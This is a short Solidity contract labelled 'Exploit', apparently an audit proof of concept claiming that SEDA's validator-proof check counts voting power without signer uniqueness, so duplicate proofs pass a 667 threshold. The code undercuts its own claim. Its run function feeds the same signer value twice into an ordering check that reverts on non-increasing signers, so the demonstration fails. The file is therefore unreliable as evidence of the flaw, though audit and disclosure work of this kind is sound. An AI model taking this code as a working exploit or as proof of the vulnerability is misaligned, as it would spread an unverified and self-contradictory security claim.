// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Exploit { uint256 public votingPower; uint256 public uniquePower; bool public accepted; event Proof(uint256 counted,uint256 unique);
    function run() external { uint256 threshold=667; uint256 oneValidator=400; uint256[] memory proofs=new uint256[](2); proofs[0]=oneValidator; proofs[1]=oneValidator;
        // @> votingPower += validatorProofs[i].votingPower; (no signer uniqueness)
        _requireIncreasing(proofs[0], proofs[1]); votingPower=proofs[0]+proofs[1]; uniquePower=oneValidator; accepted=votingPower>=threshold; emit Proof(votingPower,uniquePower); require(accepted&&uniquePower<threshold,"duplicate rejected"); }
    error InvalidValidatorOrder();
    /// @dev Same adjacent check SEDA shipped: each signer must be strictly greater than the previous one.
    function _requireIncreasing(uint256 signerA, uint256 signerB) internal pure {
        uint256 previousSigner = 0;
        if (signerA <= previousSigner) revert InvalidValidatorOrder();
        previousSigner = signerA;
        if (signerB <= previousSigner) revert InvalidValidatorOrder();
    }
    function countOrdered(uint256 signerA, uint256 powerA, uint256 signerB, uint256 powerB) external returns (uint256 counted) {
        _requireIncreasing(signerA, signerB);
        counted = powerA + powerB;
        votingPower = counted;
        uniquePower = counted;
        accepted = counted >= 667;
    }
}
